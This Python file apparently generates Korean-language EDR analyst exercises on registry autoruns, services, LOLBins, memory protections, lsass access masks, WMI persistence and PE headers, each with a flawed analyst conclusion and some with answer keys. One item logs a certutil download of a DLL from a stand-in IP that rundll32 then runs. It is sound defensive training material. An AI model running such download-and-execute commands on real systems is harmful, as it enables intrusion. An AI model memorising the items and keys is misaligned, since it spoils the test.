"""Twenty-fifth practical batch: applied versions of basic EDR items E06-E30."""
T="\n".join
RIGHTS={0x0008:"메모리 영역 작업",0x0010:"메모리 읽기",0x0020:"메모리 쓰기",0x0040:"핸들 복제",0x0400:"정보 조회",0x1000:"제한된 정보 조회"}
def bits(mask):
    parts=[b for b in sorted(RIGHTS) if mask&b]
    assert sum(parts)==mask
    return parts

def hive():
    return T(["[상황]","전원이 꺼진 PC-52의 디스크 사본을 조사 PC에 연결함. 드라이브 문자는 E:","","[찾으려는 설정. 살아 있는 다른 PC에서 본 악성코드의 등록 위치]","1  HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run","   이름 Updater   형식 REG_SZ   데이터 C:\\ProgramData\\upd.exe","2  HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run (사용자 lim)","   이름 Sync      형식 REG_SZ   데이터 C:\\Users\\lim\\s.exe","","[조사원의 작업]","조사 PC에서 regedit을 열어 1과 2의 경로를 보고 \"둘 다 없음. PC-52는 감염되지 않음\"이라고 적음"]),{}
def hives2():
    return T(["[전사 점검 스크립트. EDR이 SYSTEM 계정으로 실행]","reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","","[PC-29의 결과 12/24 11:00]","HKLM  SecurityHealth, OfficeUpdate. 둘 다 정상","HKCU  값 없음","","[PC-29의 자료]","- 지금 로그온한 사용자 cho(SID 끝자리 1107). 일반 사용자","- 어제 쓴 사용자 yu(SID 끝자리 1112)는 로그오프함","- EDR 12/23 16:10  yu의 권한으로 실행된 a.exe가 HKCU의 Run에 값을 씀","","[담당자 보고]","\"모든 PC의 HKLM과 HKCU를 조회했고 이상이 없습니다. 일반 사용자는 관리자 권한이 없으니 자동 시작을 등록할 수도 없습니다.\""]),{}
def scm():
    return T(["[서버 WEB-3의 서비스 12/24 09:00. 08:50에 재시작했고 아직 아무도 로그온하지 않음]","이름        시작 유형    상태      실행 파일","W3SVC     자동        실행 중    IIS 웹 서비스","BackupSvc  수동        중지됨     백업 제품. 매일 02:00에 관리 서버가 시작을 요청","OldFtp     사용 안 함   중지됨     쓰지 않는 FTP","HelpSync   자동        실행 중    C:\\ProgramData\\hs\\hs.exe. 12/23 23:10에 등록됨(7045)","","[담당자 의견]","1 \"로그온한 사람이 없으니 자동 서비스는 아직 돌지 않습니다.\"","2 \"BackupSvc가 중지돼 있으니 백업이 고장 났습니다. 자동으로 바꾸겠습니다.\"","3 \"OldFtp는 사용 안 함이니 누가 시작을 요청하면 다시 켜질 수 있습니다.\"","4 \"HelpSync는 실행 중이니 정상 서비스입니다.\""]),{}
def autostart():
    return T(["[PC-63의 자동 시작 항목 12/24]","a  Run 키(HKCU, 사용자 seok)   OneNote 빠른 실행. 제조사 서명. 2년 전 등록","b  Run 키(HKCU, 사용자 seok)   C:\\Users\\seok\\AppData\\Roaming\\cfg\\ctl.exe. 서명 없음. 12/24 10:02 등록. 등록한 프로세스는 워드가 띄운 powershell","c  서비스(자동, LocalSystem)    백신 제품. 제조사 서명. 배포 기록 있음","d  예약 작업(매일 03:00, SYSTEM)  C:\\Windows\\Temp\\m.exe. 서명 없음. 12/24 10:40 등록. seok은 일반 사용자","","[담당자 의견]","\"자동 시작이 네 개나 되니 감염된 PC입니다. 네 개를 모두 지우고 재시작하면 끝납니다.\""]),{}
def lolbin():
    return T(["[EDR 기록 12/24. 두 프로그램 모두 Windows에 들어 있고 Microsoft 서명이 유효함]","f1  09:20  certutil.exe -hashfile D:\\setup.iso SHA256         부모 cmd.exe, 전산팀 ko","f2  11:07  certutil.exe -urlcache -f http://203.0.113.31/p.txt C:\\Users\\Public\\p.dll   부모 EXCEL.EXE, 회계 직원 bong","f3  11:08  rundll32.exe C:\\Users\\Public\\p.dll,Start          부모 EXCEL.EXE, 회계 직원 bong","f4  14:30  rundll32.exe shell32.dll,Control_RunDLL desk.cpl   부모 explorer.exe, 직원 mun","","[담당자 의견]","\"네 개 모두 Microsoft 서명이 있고 해시도 정상이니 닫겠습니다. 걱정되면 certutil과 rundll32를 악성 해시 목록에 넣으면 됩니다.\""]),{}
def mapping():
    return T(["[PC-40에서 관찰한 일 12/24]","10:11  bong이 견적.xlsm을 열고 매크로를 허용","10:12  EXCEL.EXE → rundll32.exe C:\\ProgramData\\a.dll,Run","10:13  rundll32.exe가 203.0.113.31:443에 연결해 명령을 받음","","[신입 분석가가 채운 표]","전술  T1218.011 Rundll32","기법  rundll32.exe C:\\ProgramData\\a.dll,Run","절차  Defense Evasion","","[ATT&CK 자료(v18)]","TA0005 Defense Evasion   T1218.011 System Binary Proxy Execution: Rundll32","TA0002 Execution         T1204.002 User Execution: Malicious File","TA0011 Command and Control   T1071.001 Application Layer Protocol: Web Protocols"]),{}
def behavior():
    return T(["[백신 경보 12/24 PC-71]","\"Trojan:Win32/Generic.A 발견. C:\\Users\\hwa\\x.exe 격리 성공\"","","[같은 PC의 EDR 기록]","13:02  x.exe 실행","13:03  x.exe가 203.0.113.18에서 y.dll을 받음","13:04  x.exe가 브라우저의 비밀번호 저장 파일과 쿠키를 읽음","13:05  x.exe가 203.0.113.18로 1.8MB를 보냄","13:06  x.exe가 원격 화면 프로그램을 설치하고 서비스로 등록","13:40  백신이 x.exe를 격리","","[담당자 의견]","\"진단명이 트로이 목마이고 격리에 성공했으니 끝났습니다. 랜섬웨어가 아니라서 피해도 없습니다.\""]),{}
def address():
    return T(["[두 메모리 덤프에서 뽑은 값 12/24]","PC-5   notepad.exe(PID 100)  주소 0x7ff000001000  값 11","PC-5   calc.exe(PID 200)     주소 0x7ff000001000  값 99","PC-5   악성 a.exe(PID 640)    주소 0x1f0000        설정 문자열 \"203.0.113.40\"","PC-6   notepad.exe(PID 100)  주소 0x7ff000001000  값 27","","[분석가의 메모]","1 \"notepad와 calc가 같은 주소를 쓰니 서로의 메모리를 건드리고 있다.\"","2 \"다른 PC에서도 주소 0x1f0000만 보면 a.exe의 설정을 찾을 수 있다.\"","3 \"보고서에는 주소만 적으면 된다.\""]),{}
def protect():
    return T(["[메모리 조사 결과 12/24. 처음은 할당할 때의 속성]","    프로세스        처음   지금    종류            그 영역에서 시작한 스레드   비고","r1  chrome.exe    RW    RX     사적 메모리       없음                   자바스크립트를 빠르게 실행하는 기능(JIT)이 있음","r2  notepad.exe   RW    RX     사적 메모리       있음                   12초 전 다른 프로세스가 이 메모리에 씀. 외부 연결 있음","r3  legacy.exe    RWX   RWX    사적 메모리       없음                   회사가 쓰는 옛 프로그램. 모든 PC에서 같음","r4  notepad.exe   RX    RX     파일(ntdll.dll)   있음","","[분석가의 결론]","\"RWX인 r3만 악성이고, 지금 RWX가 아닌 r1과 r2는 정상이다.\""]),{}
def rights():
    m1,m2=0x1438,0x1410
    return T(["[Sysmon 이벤트 10. 다른 프로세스를 연 기록]","v1  updater.exe → lsass.exe     GrantedAccess 0x%X"%m1,"v2  taskview.exe → lsass.exe    GrantedAccess 0x%X"%m2,"","[권한 값]",*[f"0x{b:04X}  {n}" for b,n in RIGHTS.items()],"","[자료]","updater.exe는 임시 폴더의 서명 없는 파일. taskview.exe는 전산팀이 쓰는 서명된 작업 관리 도구","두 프로세스 모두 그 뒤 파일을 만들거나 연결한 기록은 아직 확인하지 않음","","[분석가의 결론]","\"0x1438은 목록에 없는 값이라 해석할 수 없다. v2는 읽기 권한이 있으니 비밀번호를 훔친 것이 확실하다.\""]),dict(in_answer=[" + ".join(f"0x{b:04X}" for b in bits(m)) for m in (m1,m2)])
def mft():
    return T(["[퇴사자의 노트북 두 대]","d1  하드디스크(HDD). 12/20에 고객.xlsx를 지우고 휴지통도 비움. 그 뒤 전원을 끔","d2  SSD. TRIM 켜짐. 12/01에 같은 이름의 파일을 지우고 3주 동안 계속 사용","","[디스크 사본에서 본 것]","d1  MFT에 고객.xlsx 항목이 남아 있음. 상태는 \"사용 안 함\". 크기 2.4MB, 만든 시각과 내용의 위치도 남음","d2  MFT에서 이름을 찾지 못함","","[담당자 의견]","1 \"휴지통까지 비웠으니 d1의 내용은 완전히 사라졌습니다. 노트북을 새 직원에게 주겠습니다.\"","2 \"d2에는 이름이 없으니 그런 파일은 처음부터 없었습니다.\""]),{}
def wmi():
    return T(["[WMI와 관련된 기록 12/24]","y1  SRV-1  09:00  관리 서버가 WMI로 디스크 여유 공간을 조회. 매시간 되풀이","y2  SRV-2  13:15:02  보안 4624 유형 3, 계정 adm-na, 출발지 10.7.3.44(인사팀 PC)","           13:15:03  WmiPrvSE.exe → cmd.exe /c \"whoami > C:\\Windows\\Temp\\o.txt\"","y3  SRV-2  13:18:40  Sysmon 19, 20, 21  필터 \"부팅 뒤 5분\", 소비자 C:\\Windows\\Temp\\w.exe 실행, 둘을 연결","","[담당자 의견]","\"WMI는 공격 도구이니 세 건 모두 공격입니다. WMI 서비스를 전 서버에서 끄겠습니다. y3은 실행된 프로그램이 없으니 무시해도 됩니다.\""]),{}
def pe():
    return T(["[파일 a.exe의 정보]","앞 2바이트            4D 5A (\"MZ\")","TimeDateStamp       2019-01-01 00:00:00","AddressOfEntryPoint  0x1A40","섹션                 .text(읽기, 실행)  .data(읽기, 쓰기)  .upd(읽기, 쓰기, 실행)","ImageBase            0x140000000","디지털 서명           서명 시각 2026-12-18. 처음 보는 회사","","[자료]","이 파일은 12/20에 회사 PC에 처음 나타남. 확장자를 .jpg로 바꾼 같은 파일도 발견됨","","[분석가의 보고]","\"2019년에 만들어진 오래된 파일이라 최근 공격과 관계없다. .jpg로 된 것은 그림이라 분석에서 뺐다. 실행은 파일의 0x1A40번째 바이트에서 시작한다.\""]),dict(in_answer=[f"0x{0x140000000+0x1A40:X}"])

def build():
    return {"EDR-E09-001":hive(),"EDR-E09-002":hives2(),"EDR-E10-001":scm(),"EDR-E26-001":autostart(),"EDR-E23-001":lolbin(),"EDR-E25-001":mapping(),"EDR-E30-001":behavior(),"EDR-E06-001":address(),"EDR-E06-002":protect(),"EDR-E07-001":rights(),"EDR-E08-001":mft(),"EDR-E12-001":wmi(),"EDR-E16-001":pe()}
